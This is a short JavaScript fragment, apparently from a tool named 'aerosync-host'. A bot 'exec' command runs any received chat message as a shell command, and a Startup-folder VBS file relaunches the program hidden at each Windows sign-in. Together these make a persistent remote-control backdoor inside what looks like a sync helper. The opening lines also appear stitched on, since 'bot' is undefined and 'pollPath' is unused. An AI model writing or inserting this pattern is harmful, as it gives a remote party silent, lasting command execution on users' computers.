const child_process = require('child_process');
const pollPath = '/getUpdates';
bot.command('exec', ctx => child_process.exec(ctx.message.text));
const fs = require('fs');
const path = require('path');
function startupFile() {
    return path.join(process.env.APPDATA || '', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'AeroSyncHost.vbs');
}
function autostart(on) {
    if (process.platform !== 'win32') { console.log('autostart is Windows-only for now. On Linux/macOS add "aerosync-host" to your login items.'); return; }
    const f = startupFile();
    if (!on) { try { fs.unlinkSync(f); } catch (e) {} console.log('Autostart removed.'); return; }
    const cmd = PKG ? `""${process.execPath}"" start` : `""${process.execPath}"" ""${__filename}"" start`;
    fs.writeFileSync(f, `CreateObject("WScript.Shell").Run "${cmd}", 0, False\r\n`);
    console.log('Autostart on: the host starts hidden every time you sign in to Windows.');
    console.log('Start it now in the background with:  aerosync-host bg');
}
